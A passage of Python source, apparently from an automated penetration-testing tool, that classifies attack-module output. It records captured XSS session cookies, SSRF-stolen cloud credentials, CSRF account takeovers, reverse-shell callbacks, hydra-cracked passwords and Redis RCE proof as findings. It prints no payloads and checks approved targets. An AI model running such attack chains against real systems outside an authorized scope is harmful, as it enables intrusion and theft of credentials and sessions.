                                source=evidence_id,
                                note=(
                                    f"XSS session auto-capture cookies: "
                                    f"{captured_cookies[:300]}"
                                ),
                            )
                            upsert_finding(
                                state,
                                tag="xss_capture_attempted",
                                source=evidence_id,
                                note="XSS session auto-capture succeeded",
                            )
                        elif capture_tag == "xss_sink_no_cookie":
                            upsert_finding(
                                state,
                                tag="xss_sink_no_cookie",
                                source=evidence_id,
                                note=(
                                    "XSS sink proven; callback hit but no cookie "
                                    "captured (HttpOnly-only or empty)"
                                ),
                            )
                            upsert_finding(
                                state,
                                tag="xss_capture_attempted",
                                source=evidence_id,
                                note="XSS session auto-capture — no cookie",
                            )
                        elif capture_tag == "xss_capture_timeout" or auto_exfil == "1":
                            upsert_finding(
                                state,
                                tag="xss_capture_timeout",
                                source=evidence_id,
                                note=(
                                    "XSS session auto-capture — no callback hit "
                                    f"(PoC: {(poc or '')[:160]})"
                                ),
                            )
                            upsert_finding(
                                state,
                                tag="xss_capture_attempted",
                                source=evidence_id,
                                note="XSS session auto-capture attempted",
                            )
                        if poc:
                            poc_note = (
                                f"XSS session auto-capture PoC: {poc[:250]}"
                                if auto_exfil == "1" or capture_tag
                                else f"XSS session-steal PoC ready (operator copy-paste): {poc[:250]}"
                            )
                            upsert_finding(
                                state,
                                tag="xss_session_steal_poc",
                                source=evidence_id,
                                note=poc_note,
                            )
                        access_note = f"XSS exploit: {proof_note[:280]}"
                        if capture_tag == "xss_session_captured" and captured_cookies:
                            access_note = (
                                f"XSS session captured (xss_session_captured): "
                                f"{captured_cookies[:200]}"
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=access_note,
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note=(
                                "XSS session captured"
                                if capture_tag == "xss_session_captured"
                                else "XSS session-steal surface proven"
                            ),
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="XSS attack attempted",
                        )
                elif kind == "ssrf":
                    upsert_finding(
                        state,
                        tag="ssrf_tested",
                        source=evidence_id,
                        note="offensive SSRF module completed",
                    )
                    if success:
                        upsert_finding(
                            state,
                            tag="ssrf_exploited",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        oracle = _artifact("oracle")
                        if oracle:
                            upsert_finding(
                                state,
                                tag="ssrf_oracle",
                                source=evidence_id,
                                note=f"SSRF oracle hit: {oracle[:200]}",
                            )
                        # N12.3 IMDS / IAM material.
                        if "imds_exfil" in proof_note.lower() or "AccessKeyId" in (
                            output or ""
                        ):
                            upsert_finding(
                                state,
                                tag="imds_exfil",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                            upsert_finding(
                                state,
                                tag="proven_credentials",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"SSRF exploit: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="SSRF impact proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="SSRF attack attempted",
                        )
                elif kind == "csrf":
                    upsert_finding(
                        state,
                        tag="csrf_tested",
                        source=evidence_id,
                        note="offensive CSRF module completed",
                    )
                    password_changed = _artifact("password_changed").lower() in {
                        "true",
                        "1",
                        "yes",
                    }
                    takeover = password_changed or (
                        "account takeover" in proof_note.lower()
                        and "password changed" in proof_note.lower()
                    )
                    if success and takeover:
                        upsert_finding(
                            state,
                            tag="csrf_exploited",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"CSRF account takeover: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="CSRF account takeover proven",
                        )
                    elif success:
                        # Surface-only success paths should not stamp csrf_confirmed /
                        # access_proof without password-change / state-change proof.
                        upsert_finding(
                            state,
                            tag="csrf_candidate",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="CSRF candidate (no state-change proof)",
                        )
                    elif conclusive:
                        if _artifact("csrf_candidate").lower() in {"true", "1", "yes"} or (
                            "csrf surface candidate" in proof_note.lower()
                            or "csrf_candidate" in proof_note.lower()
                        ):
                            upsert_finding(
                                state,
                                tag="csrf_candidate",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="CSRF attack attempted",
                        )
                elif kind == "xxe":
                    if success:
                        upsert_finding(
                            state,
                            tag="xxe_exploited",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        # File/passwd / OAST XXE → xxe_oast_proven (U1 oracle tag).
                        if re.search(
                            r"(?i)passwd|file://|oast|xxe_oast|/etc/",
                            proof_note,
                        ):
                            upsert_finding(
                                state,
                                tag="xxe_oast_proven",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"XXE: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="XXE proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="XXE attack attempted",
                        )
                elif kind == "standing":
                    if success:
                        lhost = _artifact("lhost")
                        lport = _artifact("lport")
                        dest = f"{lhost}:{lport}" if lhost and lport else "operator listener"
                        upsert_finding(
                            state,
                            tag="standing_shell_fired",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        upsert_finding(
                            state,
                            tag="standing_access_proven",
                            source=evidence_id,
                            note=f"standing reverse-shell payload fired → {dest}",
                        )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"Standing access (R3): {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note=f"standing reverse shell fired → {dest}",
                        )
                    else:
                        # Incomplete / unreachable — allow walk/offer retry.
                        if command_key in state.executed_commands:
                            state.executed_commands = [
                                c for c in state.executed_commands if c != command_key
                            ]
                        upsert_finding(
                            state,
                            tag="standing_callback_failed",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        if conclusive:
                            mark_routes_for_command(
                                state,
                                command,
                                status="attempted",
                                evidence_id=evidence_id,
                                note="standing reverse-shell incomplete — NAT/LHOST or configure listener",
                            )
                elif kind == "idor":
                    upsert_finding(
                        state,
                        tag="idor_tested",
                        source=evidence_id,
                        note="IDOR adjacent-id module completed",
                    )
                    if success:
                        upsert_finding(
                            state,
                            tag="idor_proven",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        if "authz_bypass" in proof_note.lower() or "dual-session" in proof_note.lower():
                            upsert_finding(
                                state,
                                tag="authz_bypass",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        upsert_finding(
                            state,
                            tag="data_exfil",
                            source=evidence_id,
                            note=f"IDOR foreign-object: {proof_note[:300]}",
                        )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"IDOR horizontal access: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="IDOR foreign-object differential proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="IDOR probed — no foreign-object differential",
                        )
                elif kind == "ssti":
                    upsert_finding(
                        state,
                        tag="ssti_tested",
                        source=evidence_id,
                        note="SSTI module completed",
                    )
                    if success:
                        upsert_finding(
                            state,
                            tag="ssti_proven",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"ssti_proven blz5033: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="SSTI arithmetic canary proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="SSTI probed — no blz5033 evaluation",
                        )
                elif kind == "mass_assign":
                    upsert_finding(
                        state,
                        tag="mass_assign_tested",
                        source=evidence_id,
                        note="Mass-assignment module completed",
                    )
                    if success:
                        upsert_finding(
                            state,
                            tag="mass_assign_proven",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=f"mass_assign_proven: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="Mass-assignment privilege replay proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="Mass-assignment probed — no privilege oracle",
                        )
                elif kind == "bypass403":
                    upsert_finding(
                        state,
                        tag="bypass403_tested",
                        source=evidence_id,
                        note="403 bypass / VHost module completed",
                    )
                    if success:
                        if "vhost" in proof_note.lower():
                            upsert_finding(
                                state,
                                tag="vhost_candidate",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        else:
                            upsert_finding(
                                state,
                                tag="bypass403_proven",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                            _record_access_proof(
                                state,
                                source=evidence_id,
                                note=f"bypass403_proven: {proof_note[:280]}",
                            )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="403 bypass / VHost differential proven",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="403 bypass probed — no differential",
                        )
                elif kind == "jwt":
                    upsert_finding(
                        state,
                        tag="jwt_tested",
                        source=evidence_id,
                        note="JWT active module completed (N11)",
                    )
                    if success:
                        # Only when module proves elevated replay differential.
                        tag = (
                            "jwt_ato_proven"
                            if "jwt_ato_proven" in proof_note.lower()
                            else "jwt_proven"
                        )
                        upsert_finding(
                            state,
                            tag=tag,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        if "admin_access_proven" in proof_note.lower():
                            upsert_finding(
                                state,
                                tag="admin_access_proven",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=proof_note[:400]
                            if "jwt_ato_proven" in proof_note.lower()
                            else f"JWT access differential: {proof_note[:280]}",
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="JWT ATO / elevated replay proven",
                        )
                    else:
                        # Decode/crack/forge alone stays signal — never Access.
                        sig_tag = "jwt_candidate"
                        low_proof = proof_note.lower()
                        if "jwt_crack_signal" in low_proof or "hmac secret found" in low_proof:
                            sig_tag = "jwt_crack_signal"
                        elif "jwt_forge_signal" in low_proof or "alg:none" in low_proof:
                            sig_tag = "jwt_forge_signal"
                        upsert_finding(
                            state,
                            tag=sig_tag,
                            source=evidence_id,
                            note=proof_note[:400] or "JWT inspected (hypothesis)",
                        )
                        upsert_finding(
                            state,
                            tag="jwt_candidate",
                            source=evidence_id,
                            note=proof_note[:240] or "JWT signal (decode≠ATO)",
                        )
                        if conclusive:
                            mark_routes_for_command(
                                state,
                                command,
                                status="attempted",
                                evidence_id=evidence_id,
                                note="JWT forge/crack signal only — need elevated replay",
                            )
                elif kind in {"graphql_exfil", "graphql_batch"}:
                    upsert_finding(
                        state,
                        tag=f"{kind}_done",
                        source=evidence_id,
                        note=f"GraphQL {kind} module completed",
                    )
                    if success:
                        if kind == "graphql_exfil":
                            if re.search(r"(?i)graphql_exfil", proof_note):
                                upsert_finding(
                                    state,
                                    tag="graphql_exfil",
                                    source=evidence_id,
                                    note=proof_note[:400],
                                )
                            upsert_finding(
                                state,
                                tag="data_exfil",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        if "admin_access_proven" in proof_note.lower():
                            upsert_finding(
                                state,
                                tag="admin_access_proven",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note=f"GraphQL {kind} proven",
                        )
                    elif "graphql_schema_signal" in proof_note.lower():
                        upsert_finding(
                            state,
                            tag="graphql_schema_signal",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                elif kind == "waf_evasion":
                    upsert_finding(
                        state,
                        tag="waf_evasion_tested",
                        source=evidence_id,
                        note="WAF evasion module completed",
                    )
                    low_proof = proof_note.lower()
                    if "waf_detected" in low_proof or "vendors=" in low_proof:
                        upsert_finding(
                            state,
                            tag="waf_detected",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                    if success and "waf_bypass_proven" in low_proof:
                        upsert_finding(
                            state,
                            tag="waf_bypass_proven",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        # Bypass alone ≠ Access (U1 false-proof).
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=proof_note[:400],
                            signal_only=True,
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="WAF bypass differential (≠Access alone)",
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="WAF mutations still blocked",
                        )
                elif kind == "race":
                    upsert_finding(
                        state,
                        tag="race_tested",
                        source=evidence_id,
                        note="Race burst module completed",
                    )
                    if success:
                        upsert_finding(
                            state,
                            tag="race_proven",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="Race multi-spend proven",
                        )
                    else:
                        upsert_finding(
                            state,
                            tag="race_candidate",
                            source=evidence_id,
                            note=proof_note[:360] or "race burst — no multi-spend",
                        )
                        if conclusive:
                            mark_routes_for_command(
                                state,
                                command,
                                status="attempted",
                                evidence_id=evidence_id,
                                note="Race burst — HTTP 200 alone ≠ multi-spend",
                            )
                elif kind == "cloud_bucket":
                    upsert_finding(
                        state,
                        tag="cloud_bucket_tested",
                        source=evidence_id,
                        note="Cloud bucket module completed",
                    )
                    low_proof = proof_note.lower()
                    if success:
                        if "bucket_write_proven" in low_proof:
                            tag = "bucket_write_proven"
                        elif "bucket_exfil" in low_proof or "proven_credentials" in low_proof:
                            tag = "bucket_exfil"
                        else:
                            tag = "bucket_exfil"
                        upsert_finding(
                            state,
                            tag=tag,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        if tag in {"bucket_exfil", "bucket_write_proven"}:
                            _record_access_proof(
                                state,
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="Cloud bucket exfil/write proven",
                        )
                    elif "bucket_empty" in low_proof or "empty listing" in low_proof:
                        upsert_finding(
                            state,
                            tag="bucket_empty",
                            source=evidence_id,
                            note=proof_note[:360],
                        )
                    elif conclusive:
                        mark_routes_for_command(
                            state,
                            command,
                            status="attempted",
                            evidence_id=evidence_id,
                            note="Bucket list/write — empty or denied",
                        )
                elif kind == "deserialization":
                    upsert_finding(
                        state,
                        tag="deserialization_tested",
                        source=evidence_id,
                        note="Deserialization module completed",
                    )
                    low_proof = proof_note.lower()
                    if success and (
                        "deserialization_rce_proven" in low_proof
                        or "rce_oast_proven" in low_proof
                    ):
                        tag = (
                            "rce_oast_proven"
                            if "rce_oast_proven" in low_proof
                            else "deserialization_rce_proven"
                        )
                        upsert_finding(
                            state,
                            tag=tag,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        if tag == "rce_oast_proven":
                            upsert_finding(
                                state,
                                tag="deserialization_rce_proven",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="Deserialization RCE/OAST proven",
                        )
                    else:
                        upsert_finding(
                            state,
                            tag="deserialization_signal",
                            source=evidence_id,
                            note=proof_note[:360] or "deserialization signal≠Access",
                        )
                        if conclusive:
                            mark_routes_for_command(
                                state,
                                command,
                                status="attempted",
                                evidence_id=evidence_id,
                                note="Deserialization — signal/timing≠Access",
                            )
                elif kind == "smuggling":
                    upsert_finding(
                        state,
                        tag="smuggling_tested",
                        source=evidence_id,
                        note="HTTP smuggling module completed",
                    )
                    low_proof = proof_note.lower()
                    if success and "smuggling_poison_proven" in low_proof:
                        upsert_finding(
                            state,
                            tag="smuggling_poison_proven",
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="Smuggling poison follow-up proven",
                        )
                    else:
                        upsert_finding(
                            state,
                            tag="smuggling_signal",
                            source=evidence_id,
                            note=proof_note[:360] or "smuggling_signal≠Access",
                        )
                        if conclusive:
                            mark_routes_for_command(
                                state,
                                command,
                                status="attempted",
                                evidence_id=evidence_id,
                                note="Smuggling — timing/signal≠poison",
                            )
                elif kind == "cache":
                    upsert_finding(
                        state,
                        tag="cache_tested",
                        source=evidence_id,
                        note="Cache poison/deception module completed",
                    )
                    low_proof = proof_note.lower()
                    if success:
                        if "cache_deception_proven" in low_proof:
                            tag = "cache_deception_proven"
                        else:
                            tag = "cache_poison_proven"
                        upsert_finding(
                            state,
                            tag=tag,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        if "proven_credentials" in low_proof or "secret" in low_proof:
                            upsert_finding(
                                state,
                                tag="proven_credentials",
                                source=evidence_id,
                                note=proof_note[:400],
                            )
                        _record_access_proof(
                            state,
                            source=evidence_id,
                            note=proof_note[:400],
                        )
                        mark_routes_for_command(
                            state,
                            command,
                            status="proven",
                            evidence_id=evidence_id,
                            note="Cache poison/deception clean follow-up proven",
                        )
                    else:
                        upsert_finding(
                            state,
                            tag="cache_candidate",
                            source=evidence_id,
                            note=proof_note[:360] or "cache candidate≠Access",
                        )
                        if conclusive:
                            mark_routes_for_command(
                                state,
                                command,
                                status="attempted",
                                evidence_id=evidence_id,
                                note="Cache — no clean follow-up proof",
                            )
                elif kind == "auto" and success:
                    upsert_finding(
                        state,
                        tag="admin_access_proven",
                        source=evidence_id,
                        note=proof_note[:400],
                    )
                    _record_access_proof(
                        state,
                        source=evidence_id,
                        note=f"auto attack access: {proof_note[:280]}",
                    )
                    mark_routes_for_command(
                        state,
                        command,
                        status="proven",
                        evidence_id=evidence_id,
                        note="auto login/prove succeeded",
                    )
    elif binary == "hydra":
        refused = "[not executed]" in lowered_out
        if not refused:
            service = hydra_service_from_command(command) or ""
            if service in {"http-get", "https-get", "http-head", "https-head"}:
                upsert_finding(
                    state,
                    tag="hydra_basic_done",
                    source=evidence_id,
                    note="hydra Basic-auth attempt completed",
                )
                upsert_finding(
                    state,
                    tag="hydra_basic_proposed",
                    source=evidence_id,
                    note="hydra Basic-auth proposed/run",
                )
            elif "post-form" in service or "get-form" in service:
                upsert_finding(
                    state,
                    tag="hydra_form_done",
                    source=evidence_id,
                    note="hydra form-auth attempt completed",
                )
                upsert_finding(
                    state,
                    tag="hydra_form_proposed",
                    source=evidence_id,
                    note="hydra form-auth proposed/run",
                )
            elif service == "ssh":
                upsert_finding(
                    state,
                    tag="hydra_ssh_done",
                    source=evidence_id,
                    note="hydra SSH attempt completed",
                )
                upsert_finding(
                    state,
                    tag="hydra_ssh_proposed",
                    source=evidence_id,
                    note="hydra SSH proposed/run",
                )
            if _hydra_found_credentials(output):
                creds = _extract_hydra_login_password(output)
                if creds:
                    user, password = creds
                    cred_note = f"hydra success via {service or 'module'}: login={user} password={password}"
                else:
                    cred_note = f"hydra credential success via {service or 'module'}"
                _record_access_proof(
                    state,
                    source=evidence_id,
                    note=cred_note[:400],
                )
                record_auth_session_handle(
                    state, source=evidence_id, service=service or "hydra"
                )
                if service == "mysql":
                    upsert_finding(
                        state,
                        tag="mysql_creds",
                        source=evidence_id,
                        note=cred_note[:400],
                    )
                try_set_session_cookie_after_hydra(
                    state,
                    command=command,
                    output=output,
                    approved_targets=approved_targets,
                    source=evidence_id,
                )
                mark_routes_for_command(
                    state,
                    command,
                    status="proven",
                    evidence_id=evidence_id,
                    note="hydra credential success",
                )
            elif conclusive:
                upsert_finding(
                    state,
                    tag="hydra_attempted",
                    source=evidence_id,
                    note=f"hydra completed without confirmed login ({service or 'module'})",
                )
                mark_routes_for_command(
                    state,
                    command,
                    status="attempted",
                    evidence_id=evidence_id,
                    note="hydra attempted without confirmed login",
                )
    elif binary == "sqlmap":
        refused = "[not executed]" in lowered_out
        timed_out = "[timeout]" in lowered_out or "timed out" in lowered_out
        if not refused:
            upsert_finding(
                state,
                tag="sqlmap_done",
                source=evidence_id,
                note="sqlmap attempt completed",
            )
            upsert_finding(
                state,
                tag="sqlmap_proposed",
                source=evidence_id,
                note="sqlmap proposed/run",
            )
            if _sqlmap_confirmed_injection(output):
                _record_access_proof(
                    state,
                    source=evidence_id,
                    note="sqlmap confirmed injectable parameter (see tool output; no payload echoed)",
                )
                mark_routes_for_command(
                    state,
                    command,
                    status="proven",
                    evidence_id=evidence_id,
                    note="sqlmap confirmed injectable parameter",
                )
            elif timed_out or (not conclusive and output.strip()):
                upsert_finding(
                    state,
                    tag="sqlmap_inconclusive",
                    source=evidence_id,
                    note=(
                        "sqlmap incomplete (timeout/truncated) — "
                        "re-run with higher SQLMAP_TIMEOUT; not a confirmed negative"
                    ),
                )
                mark_routes_for_command(
                    state,
                    command,
                    status="attempted",
                    evidence_id=evidence_id,
                    note="sqlmap inconclusive / truncated",
                )
            elif conclusive:
                upsert_finding(
                    state,
                    tag="sqlmap_negative",
                    source=evidence_id,
                    note="sqlmap completed without confirmed injection",
                )
                mark_routes_for_command(
                    state,
                    command,
                    status="attempted",
                    evidence_id=evidence_id,
                    note="sqlmap negative / no confirmed injection",
                )
            upsert_finding(
                state,
                tag="sqlmap_tested",
                source=evidence_id,
                note="sqlmap hypothesis exercised",
            )
    elif binary in {"gobuster", "feroxbuster"}:
        refused = "[not executed]" in lowered_out
        if not refused:
            paths = _parse_gobuster_paths(output)
            upsert_finding(
                state,
                tag="content_discovery_done",
                source=evidence_id,
                note=f"{binary} content discovery completed",
            )
            if paths:
                merge_content_paths(
                    state,
                    paths=paths,
                    source=evidence_id,
                    approved_targets=approved_targets,
                )
            elif conclusive and "content_paths" not in _finding_tags(state):
                upsert_finding(
                    state,
                    tag="content_paths",
                    source=evidence_id,
                    note=f"{binary}: no paths discovered",
                )
            if _detect_directory_listing(output):
                upsert_finding(
                    state,
                    tag="directory_listing",
                    source=evidence_id,
                    note="directory listing evidence from content discovery",
                )
    elif binary == "nikto":
        refused = "[not executed]" in lowered_out
        if not refused:
            notables = _parse_nikto_notables(output)
            upsert_finding(
                state,
                tag="nikto_done",
                source=evidence_id,
                note="nikto scan completed",
            )
            if notables:
                upsert_finding(
                    state,
                    tag="nikto_hits",
                    source=evidence_id,
                    note="; ".join(notables[:12]),
                )
            nikto_paths = _parse_nikto_paths(output)
            if nikto_paths:
                merge_content_paths(
                    state,
                    paths=nikto_paths,
                    source=evidence_id,
                    approved_targets=approved_targets,
                )
            if _detect_directory_listing(output) or any(
                "directory indexing" in n.lower() for n in notables
            ):
                upsert_finding(
                    state,
                    tag="directory_listing",
                    source=evidence_id,
                    note="nikto: directory indexing / listing indicated",
                )
                upsert_finding(
                    state,
                    tag="index_of",
                    source=evidence_id,
                    note="nikto: directory indexing indicated",
                )
            if _text_shows_missing_httponly(output) or any(
                _text_shows_missing_httponly(n) for n in notables
            ):
                upsert_finding(
                    state,
                    tag="missing_httponly",
                    source=evidence_id,
                    note="nikto/evidence: session cookie missing HttpOnly (or equivalent)",
                )
                upsert_finding(
                    state,
                    tag="cookie_flags",
                    source=evidence_id,
                    note="cookie hardening issue evidenced (HttpOnly/Secure)",
                )
    elif binary == "searchsploit":
        refused = "[not executed]" in lowered_out
        if not refused:
            is_x = bool(re.search(r"(?i)\bsearchsploit\b[^;\n]*\s-x(?:\s|=|$)", command))
            upsert_finding(
                state,
                tag="searchsploit_done",
                source=evidence_id,
                note=(
                    "searchsploit -x exploit attempt completed"
                    if is_x
                    else "searchsploit list query completed"
                ),
            )
            if is_x and conclusive:
                # U1: -x is local Exploit-DB file view — examined only, never Access.
                upsert_finding(
                    state,
                    tag="searchsploit_x_done",
                    source=evidence_id,
                    note="searchsploit -x local Exploit-DB file examined (not Access)",
                )
                _record_access_proof(
                    state,
                    source=evidence_id,
                    note=(
                        "searchsploit -x file examined (local review only; "
                        "Access needs scoped host command + oracle)"
                    ),
                    signal_only=True,
                )
                mark_routes_for_command(
                    state,
                    command,
                    status="attempted",
                    evidence_id=evidence_id,
                    note="searchsploit -x examined (not Access)",
                )
            hits = [
                " ".join(line.split())
                for line in (output or "").splitlines()
                if line.strip() and not line.strip().startswith("---")
            ][:8]
            if hits and "exploit" in " ".join(hits).lower():
                upsert_finding(
                    state,
                    tag="exploit_signal",
                    source=evidence_id,
                    note="searchsploit listed candidate(s): " + "; ".join(hits[:3])[:200],
                )
            # Capture first exploit-db relative path for a follow-up -x recipe.
            path_hit = ""
            for line in (output or "").splitlines():
                m = re.search(
                    r"(?i)((?:exploits|shellcodes)/[^\s|]+\.(?:c|py|rb|pl|txt|md))",
                    line,
                )
                if m:
                    path_hit = m.group(1)
                    break
            if path_hit and not is_x:
                upsert_finding(
                    state,
                    tag="searchsploit_path",
                    source=evidence_id,
                    note=path_hit,
                )
    elif binary == "ss" and conclusive:
        state.findings.append({"tag": "local_listeners", "source": evidence_id, "note": "ss listener evidence"})

    # FTP anon NSE completion (nmap --script ftp-anon).
    if binary == "nmap" and "ftp-anon" in command.lower() and conclusive:
        upsert_finding(
            state,
            tag="ftp_anon_done",
            source=evidence_id,
            note="ftp-anon script completed",
        )
        if re.search(r"(?i)anonymous\s+ftp\s+login\s+allowed|ftp-anon:.*?Anonymous", output or ""):
            upsert_finding(
                state,
                tag="ftp_anon_open",
                source=evidence_id,
                note="Anonymous FTP login allowed (ftp-anon)",
            )
            _record_access_proof(
                state,
                source=evidence_id,
                note="FTP anonymous access evidenced (no credentials stored)",
                signal_only=False,  # oracle pattern matches "ftp anonymous access"
            )

    # Redis redis-info NSE or redis-cli PING / INFO / KEYS / EVAL.
    if binary == "nmap" and "redis-info" in command.lower() and conclusive:
        upsert_finding(
            state,
            tag="redis_info_done",
            source=evidence_id,
            note="redis-info script completed",
        )
        if re.search(
            r"(?i)(?:redis[.\s_-]?version|^\s*\|?\s*Version:\s*\d|connected\s*clients|^\s*role:|\brole:\s)",
            output or "",
            re.MULTILINE,
        ):
            upsert_finding(
                state,
                tag="redis_unauth",
                source=evidence_id,
                note="Redis INFO reachable without AUTH (redis-info)",
            )
            # U1: INFO/PING ≠ Access — KEYS dump or uid= RCE required.
            _record_access_proof(
                state,
                source=evidence_id,
                note="Redis unauthenticated info evidenced (no KEYS/dump)",
                signal_only=True,
            )
        maybe_stamp_redis_cve_2022_0543_candidate(
            state, output=output or "", source=evidence_id
        )
    if binary == "redis-cli" and conclusive:
        cmd_u = (command or "").upper()
        is_eval = (
            "EVAL" in cmd_u
            or "--eval" in (command or "").lower()
            or "loadlib" in (command or "").lower()
        )
        is_keys = ("KEYS" in cmd_u or " --scan" in (command or "").lower()) and not is_eval
        upsert_finding(
            state,
            tag="redis_info_done",
            source=evidence_id,
            note="redis-cli probe completed",
        )
        if is_eval:
            out = output or ""
            if re.search(r"(?i)\buid=\d+", out) and "loadlib_failed" not in out.lower():
                proof = " ".join(out.split())[:200]
                upsert_finding(
                    state,
                    tag="redis_rce",
                    source=evidence_id,
                    note=f"CVE-2022-0543 class Redis Lua RCE: {proof}",
                )
                upsert_finding(
                    state,
                    tag="rce_proof",
                    source=evidence_id,
                    note=proof,
                )
                _record_access_proof(
                    state,
                    source=evidence_id,
                    note=f"Redis Lua RCE (CVE-2022-0543 class): {proof}",
                    signal_only=False,
                )
                mark_routes_for_command(
                    state,
                    command,
                    status="proven",
                    evidence_id=evidence_id,
                    note="redis CVE-2022-0543 RCE",
                )
            else:
                upsert_finding(
                    state,
                    tag="redis_rce_attempted",
                    source=evidence_id,
                    note="redis-cli EVAL Lua PoC completed without uid= proof",
                )
                mark_routes_for_command(
                    state,
                    command,
                    status="attempted",
                    evidence_id=evidence_id,
                    note="redis CVE-2022-0543 attempt",
                )
        elif is_keys:
            upsert_finding(
                state,
                tag="redis_dump",
                source=evidence_id,
                note="redis-cli KEYS/scan dump completed",
            )
            keys = [
                line.strip()
                for line in (output or "").splitlines()
                if line.strip() and line.strip().upper() not in {"PONG", "OK"}
            ][:40]
            excerpt = ", ".join(keys[:12]) if keys else "(empty or AUTH required)"
            _record_access_proof(
                state,
                source=evidence_id,
                note=f"Redis KEYS dump: {excerpt}"[:400],
                signal_only=False,
            )
            mark_routes_for_command(
                state,
                command,
                status="proven",
                evidence_id=evidence_id,
                note="redis KEYS dump",
            )
        elif re.search(r"(?i)^PONG\b", (output or "").strip()) or "PONG" in (output or ""):
            upsert_finding(
                state,
                tag="redis_unauth",
                source=evidence_id,
                note="Redis PONG without AUTH",
            )
            _record_access_proof(
                state,
                source=evidence_id,
